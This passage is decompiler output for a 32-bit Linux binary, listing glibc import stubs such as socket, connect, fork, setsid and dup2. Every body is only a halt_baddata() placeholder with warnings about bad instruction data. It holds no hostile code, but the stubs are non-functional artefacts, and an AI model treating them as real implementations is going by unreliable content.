                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* srand@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION open @ 08072014 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int open(char *__file,int __oflag,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* open@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION connect @ 08072018 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* connect@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION mmap @ 0807201c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * mmap(void *__addr,size_t __len,int __prot,int __flags,int __fd,__off_t __offset)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* mmap@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getpid @ 08072020 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t getpid(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getpid@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strerror @ 08072024 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strerror(int __errnum)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strerror@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getsockname @ 08072028 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockname(int __fd,sockaddr *__addr,socklen_t *__len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getsockname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __cxa_atexit @ 0807202c */

/* WARNING: Control flow encountered bad instruction data */

void __cxa_atexit(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __cxa_atexit@@GLIBC_2.1.3 */
  halt_baddata();
}



/* FUNCTION random @ 08072030 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long random(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* random@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION signal @ 08072034 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__sighandler_t signal(int __sig,__sighandler_t __handler)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* signal@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __gmon_start__ @ 08072038 */

/* WARNING: Control flow encountered bad instruction data */

void __gmon_start__(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}



/* FUNCTION realloc @ 0807203c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * realloc(void *__ptr,size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* realloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION localtime @ 08072040 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

tm * localtime(time_t *__timer)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* localtime@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strchr @ 08072044 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strchr(char *__s,int __c)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strchr@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION vsnprintf @ 08072048 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vsnprintf(char *__s,size_t __maxlen,char *__format,__gnuc_va_list __arg)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* vsnprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION recv @ 0807204c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* recv@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getenv @ 08072050 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * getenv(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getenv@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION calloc @ 08072054 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * calloc(size_t __nmemb,size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* calloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strncpy @ 08072058 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strncpy(char *__dest,char *__src,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strncpy@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION write @ 0807205c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t write(int __fd,void *__buf,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* write@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sendto @ 08072060 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sendto@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION listen @ 08072064 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int listen(int __fd,int __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* listen@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sendmsg @ 08072068 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t sendmsg(int __fd,msghdr *__message,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sendmsg@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fgets @ 0807206c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * fgets(char *__s,int __n,FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fgets@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION memset @ 08072070 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memset(void *__s,int __c,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* memset@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setitimer @ 08072074 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setitimer(__itimer_which_t __which,itimerval *__new,itimerval *__old)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setitimer@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setsid @ 08072078 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t setsid(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setsid@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __libc_start_main @ 0807207c */

/* WARNING: Control flow encountered bad instruction data */

void __libc_start_main(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __libc_start_main@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION htons @ 08072080 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t htons(uint16_t __hostshort)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* htons@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION read @ 08072084 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* read@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION perror @ 08072088 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void perror(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* perror@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gettimeofday @ 0807208c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gettimeofday(timeval *__tv,__timezone_ptr_t __tz)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gettimeofday@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strtol @ 08072090 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long strtol(char *__nptr,char **__endptr,int __base)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strtol@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION free @ 08072094 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void free(void *__ptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* free@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION accept @ 08072098 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int accept(int __fd,sockaddr *__addr,socklen_t *__addr_len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* accept@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION ioctl @ 0807209c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int ioctl(int __fd,ulong __request,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* ioctl@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION socket @ 080720a0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int socket(int __domain,int __type,int __protocol)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* socket@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION dup2 @ 080720a4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int dup2(int __fd,int __fd2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* dup2@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getrlimit @ 080720a8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Enum "__rlimit_resource": Some values do not have unique names */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getrlimit(__rlimit_resource_t __resource,rlimit *__rlimits)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getrlimit@@GLIBC_2.2 */
  halt_baddata();
}



/* FUNCTION __ctype_b_loc @ 080720ac */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ushort ** __ctype_b_loc(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __ctype_b_loc@@GLIBC_2.3 */
  halt_baddata();
}



/* FUNCTION inet_aton @ 080720b0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int inet_aton(char *__cp,in_addr *__inp)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* inet_aton@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fclose @ 080720b4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fclose(FILE *__stream)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fclose@@GLIBC_2.1 */
  halt_baddata();
}



/* FUNCTION ntohs @ 080720b8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint16_t ntohs(uint16_t __netshort)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* ntohs@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fsync @ 080720bc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fsync(int __fd)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fsync@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strtoul @ 080720c0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ulong strtoul(char *__nptr,char **__endptr,int __base)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strtoul@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fopen @ 080720c4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

FILE * fopen(char *__filename,char *__modes)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fopen@@GLIBC_2.1 */
  halt_baddata();
}



/* FUNCTION unlink @ 080720c8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int unlink(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* unlink@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcpy @ 080720cc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcpy(char *__dest,char *__src)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcpy@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION printf @ 080720d0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int printf(char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* printf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION chdir @ 080720d4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int chdir(char *__path)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* chdir@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION bind @ 080720d8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int bind(int __fd,sockaddr *__addr,socklen_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* bind@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION atol @ 080720dc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

long atol(char *__nptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* atol@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION atoi @ 080720e0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int atoi(char *__nptr)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* atoi@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcasecmp @ 080720e4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcasecmp(char *__s1,char *__s2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcasecmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION srandom @ 080720e8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void srandom(uint __seed)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* srandom@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION close @ 080720ec */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int close(int __fd)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* close@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fwrite @ 080720f0 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

size_t fwrite(void *__ptr,size_t __size,size_t __n,FILE *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fwrite@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fprintf @ 080720f4 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int fprintf(FILE *__stream,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION time @ 080720f8 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

time_t time(time_t *__timer)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* time@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION malloc @ 080720fc */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * malloc(size_t __size)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* malloc@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gethostname @ 08072100 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int gethostname(char *__name,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gethostname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setrlimit @ 08072104 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Enum "__rlimit_resource": Some values do not have unique names */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setrlimit(__rlimit_resource_t __resource,rlimit *__rlimits)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setrlimit@@GLIBC_2.2 */
  halt_baddata();
}



/* FUNCTION poll @ 08072108 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int poll(pollfd *__fds,nfds_t __nfds,int __timeout)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* poll@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION readlink @ 0807210c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t readlink(char *__path,char *__buf,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* readlink@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION memmove @ 08072110 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void * memmove(void *__dest,void *__src,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* memmove@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcat @ 08072114 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strcat(char *__dest,char *__src)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcat@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION send @ 08072118 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* send@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION puts @ 0807211c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int puts(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* puts@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION recvmsg @ 08072120 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvmsg(int __fd,msghdr *__message,int __flags)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* recvmsg@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION fork @ 08072124 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

__pid_t fork(void)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* fork@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setsockopt @ 08072128 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setsockopt@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION sscanf @ 0807212c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int sscanf(char *__s,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* sscanf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION __fxstat @ 08072130 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int __fxstat(int __ver,int __fildes,stat *__stat_buf)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* __fxstat@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION htonl @ 08072134 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

uint32_t htonl(uint32_t __hostlong)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* htonl@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strncmp @ 08072138 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strncmp(char *__s1,char *__s2,size_t __n)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strncmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION vfprintf @ 0807213c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int vfprintf(FILE *__s,char *__format,__gnuc_va_list __arg)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* vfprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION munmap @ 08072140 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int munmap(void *__addr,size_t __len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* munmap@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION getsockopt @ 08072144 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int getsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t *__optlen)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* getsockopt@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION snprintf @ 08072148 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* snprintf@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strdup @ 0807214c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

char * strdup(char *__s)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strdup@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION gethostbyname @ 08072150 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

hostent * gethostbyname(char *__name)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* gethostbyname@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION recvfrom @ 08072154 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* recvfrom@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION strcmp @ 08072158 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int strcmp(char *__s1,char *__s2)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* strcmp@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION setenv @ 0807215c */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int setenv(char *__name,char *__value,int __replace)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* setenv@@GLIBC_2.0 */
  halt_baddata();
}



/* FUNCTION exit @ 08072160 */

/* WARNING: Control flow encountered bad instruction data */
/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void exit(int __status)

{
                    /* WARNING: Bad instruction - Truncating control flow here */
                    /* exit@@GLIBC_2.0 */
  halt_baddata();
}


